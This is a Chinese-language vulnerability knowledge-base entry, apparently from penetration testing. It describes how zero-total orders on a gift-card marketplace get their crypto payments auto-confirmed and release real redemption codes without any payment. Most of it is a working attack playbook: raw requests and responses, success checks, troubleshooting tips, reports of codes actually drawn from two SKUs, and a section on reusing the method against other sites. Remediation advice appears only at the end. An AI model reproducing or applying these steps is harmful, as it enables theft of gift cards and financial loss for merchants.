# 0 金额 crypto 支付单被自动确认 → 免支付完成订单并取出真实兑换码

## 一句话结论
`POST /api/payments/crypto` 按订单 `total` 生成支付单。当 `total=0` 时支付单 `amountUsd=0 / amountCrypto=0`，服务端的「链上到账核对」对 0 应付额没有特判，直接把 `amountReceived=0 / txHash=null` 的空单判定为**已收足**：`status=CONFIRMED` 并写 `confirmedAt`，订单联动 `COMPLETED / PAID`，买家立即从 `/api/orders/{id}/delivery` 取走 vault 中真实兑换码。平台侧无任何链上入账。

## 与相邻缺陷的分工（避免重复理解）
- 本条目 = **支付校验层**缺陷：只要订单 total=0，crypto 支付单会被自动确认放行。
- 卖家亚分改价 → total=0 的构造链见 kb#906（价格/取整层缺陷）。
- 两层互相独立：即便价格取整被修，任何让订单金额归零的路径（100% 折扣、优惠券叠加、数量/税费边界）落到 total=0 仍可零成本出码。
- 与 kb#890（payments/crypto 的 orderId 存在性 oracle）、kb#916（纠纷自退款不回收码）是不同面，可并存。

## 机制要点（判定为什么成立）
「到账核对」通常写成 `received >= due`。`due=0` 时不等式恒真（`0 >= 0`），无需任何 tx 即满足确认条件；而金额 >0 的单必须等真实链上入账。表现为：
- 0 金额单：建单后数秒内 `CONFIRMED`，`amountReceived=0`、`txHash=null`、`confirmedAt` 有值；
- 正金额单：同窗口长期 `PENDING`、`confirmedAt=null`。

## 前置条件
1. 任意已登录普通 USER 会话（该站 `/api/auth/register` 无验证码可自助注册，见 kb#873）。
2. 一笔 `total=0` 且 `status=PENDING / paymentStatus=PENDING` 的订单，下单时 `paymentMethod` 选该站下发的 crypto 通道枚举值（以站点前端常量或普通订单回显为准，不要照抄）。
   - 构造方式 A：卖家把 listing 价格改到 `0 < price < 0.005`，结算按 2 位 half-up 得 total=0（完整链与边界表见 kb#906）。
   - 构造方式 B：任何折扣/优惠券/税费/数量组合导致结算金额归零。
3. 直连源站（`curl --noproxy '*'` 或 `requests(trust_env=False)`），走代理会导致响应体形态改写、造成假阴性。

## 复现步骤（原始请求）

```bash
BASE=https://<target>; JB=jar_buyer.txt; JS=jar_seller.txt

# 0) 基线：订单必须是 total=0 / PENDING
curl -sk --noproxy '*' -b $JB "$BASE/api/orders/<ORDER_ID>"
# 200 {"id":"<ORDER_ID>","status":"PENDING","total":0,"paymentStatus":"PENDING"}
```

```http
POST /api/payments/crypto HTTP/1.1
Host: <target>
Cookie: __Secure-next-auth.session-token=<BUYER>
Content-Type: application/json

{"orderId":"<ORDER_ID>","coin":"<COIN_ENUM>"}
```

```json
201 {"payment":{"id":"<PAYMENT_ID>","amountUsd":0,"amountCrypto":0,"cryptoPrice":1,
     "amountReceived":0,"status":"PENDING","address":"<PLATFORM_DEPOSIT_ADDR>",
     "derivationPath":"m/44'/195'/0'/0/<N>","txHash":null}}
```

**不做任何链上转账**，4~10 秒后轮询：

```http
GET /api/payments/crypto/<PAYMENT_ID> HTTP/1.1
Host: <target>
Cookie: __Secure-next-auth.session-token=<BUYER>
```

```json
200 {"payment":{"amountUsd":0,"amountCrypto":0,"amountReceived":0,"txHash":null,
     "status":"CONFIRMED","confirmedAt":"<ISO8601>",
     "order":{"total":0,"status":"COMPLETED"}}}
```

```http
GET /api/orders/<ORDER_ID>/delivery HTTP/1.1
Host: <target>
Cookie: __Secure-next-auth.session-token=<BUYER>
```

```json
200 {"codes":["XXXXX-XXXXX-XXXXX"],"isFirstView":true,"viewedAt":null}
```

库存对照（用卖家会话读卡池）：

```bash
curl -sk --noproxy '*' -b $JS "$BASE/api/listings/<LISTING>/codes"
# 变更前 {"available":39,"used":11} → 变更后 {"available":38,"used":12}   ← 真实出库
```

收尾：卖家 `PATCH /api/listings/<LISTING>` 把 price 恢复原价并 `GET` 回读确认。

## 判据清单（必须全中）
1. 建单响应 `amountUsd === 0` 且 `amountCrypto === 0`（金额非 0 则换单，不要硬试）。
2. 全程无链上转账：`amountReceived` 始终 0、`txHash` 始终 null。
3. 支付单在秒级内变 `CONFIRMED` 且 `confirmedAt` 非空。
4. 订单同步 `status=COMPLETED`、`paymentStatus=PAID`、`total=0`。
5. `/api/orders/{id}/delivery` 返回非空 `codes[]`，且与卡池可用数联动（available-1 / used+1）。
6. **对照组**：同一买家同期一笔正常金额（如 4.89）订单的支付单在同一窗口反复轮询必须保持 `PENDING / confirmedAt=null`。对照组也自动确认 → 说明确认逻辑整体失效（结论要改口径，不是 0 金额特判）。

## 跨 SKU 复现（本环境实测）
同一流程在 2 个 SKU 独立成立：
- `steam-wallet-5`（原价 4.89 → 改 0.001）：支付单 amountUsd=0，4 秒 `CONFIRMED`，订单 `COMPLETED/PAID`，`/delivery` 出码，vault 39/11 → 38/12。
- `google-play-gc-5`（原价 4.89 → 改 0.001）：同样 4 秒 `CONFIRMED`，出码，vault 49/1 → 48/2。
- 对照组 `4.89 USD` 正常单：同窗口持续 `PENDING`、`amountReceived=0`、`confirmedAt=null`，数分钟不变。

## 失败时的常见原因
- **支付单一直 PENDING**：订单金额其实 >0（先看 `amountUsd`）；或该通道确实要真实到账；或该订单已被其它支付单占用。
- **创建支付单 400/409**：订单不是 PENDING、或 `paymentMethod` 不是 crypto 族、或已存在支付单（先查 `GET /api/payments/crypto/<ORDER_ID>`）。
- **确认了但订单不 COMPLETED**：看 `order.paymentStatus` 与订单详情；可能是支付单与订单没绑定到同一 orderId（orderId 是 25 位 cuid，不是 payment id）。
- **`/delivery` 返回空**：订单未到 COMPLETED/PAID；或卡池为空（先读 `/api/listings/{id}/codes` 的 available）。
- **vault 计数不动**：先怀疑回显伪造/缓存，不要下结论；换 SKU 或用卖家会话复读。
- **响应体被改写/形态异常**：走了代理，改用 `--noproxy '*'` 直连并重测。
- **0 金额单被判非法直接拒建**：目标已加金额下限（≥0.01）或已特判 0，本路径不可用。

## 影响面
任何能让订单 total=0 的账号，无需任何资金与链上交易即可兑换真实礼品卡。全站多品牌礼品卡 SKU（Steam / Google Play / PlayStation / Amazon / Xbox / Apple / Nintendo / Netflix / Razer / Binance / Flipkart 等，卡池多为满库）在同一支付逻辑下均可被零成本搬空；平台侧无任何入账，损失为全部礼品卡面值。可与 kb#906 的亚分改价链串联成「改价 → 下单 → 0 元自动确认 → 出码」的完整获卡链。

## 通用化：打其它站怎么复用这套判据
1. 找「按订单金额生成支付单」的接口（crypto/钱包/第三方聚合均可）。
2. 先造一笔金额为 0 的订单（改价、100% 折扣、优惠券、数量/税费边界）。
3. 建支付单，看金额字段是否为 0；**不付款**，短窗口轮询状态。
4. 同时跑一笔正常金额的同通道支付单作对照。
5. 命中判据：0 金额单 `CONFIRMED` 且 `amountReceived=0 / txHash=null`，而正金额对照持续 `PENDING`。
6. 立刻验证下游：订单状态是否翻转、是否直接发码/发货、库存是否真实扣减；三者齐全才算打通。

## 证伪条件
出现任一则结论不成立：
1. 0 金额支付单保持 PENDING、不自动确认；
2. 确认要求 `amountReceived > 0` 或真实 `txHash`；
3. 支付单确认后订单不随之 COMPLETED/PAID；
4. `/delivery` 返回空或与卡池无关的固定串；
5. 卡池计数不随发码变化。

## 修复方向（供报告用）
- 建单侧：`total <= 0` 的订单禁止创建链上支付单，直接走「无需支付」的内部结算（不经支付状态机）。
- 核对侧：`due == 0` 必须显式特判为「不适用链上核对」，且要求 `amountReceived > 0` 才能置 CONFIRMED；确认动作与订单状态翻转用同一事务/幂等键。
- 发码侧：`/delivery` 前强制校验 `paymentStatus=PAID` 且支付渠道对账凭证存在。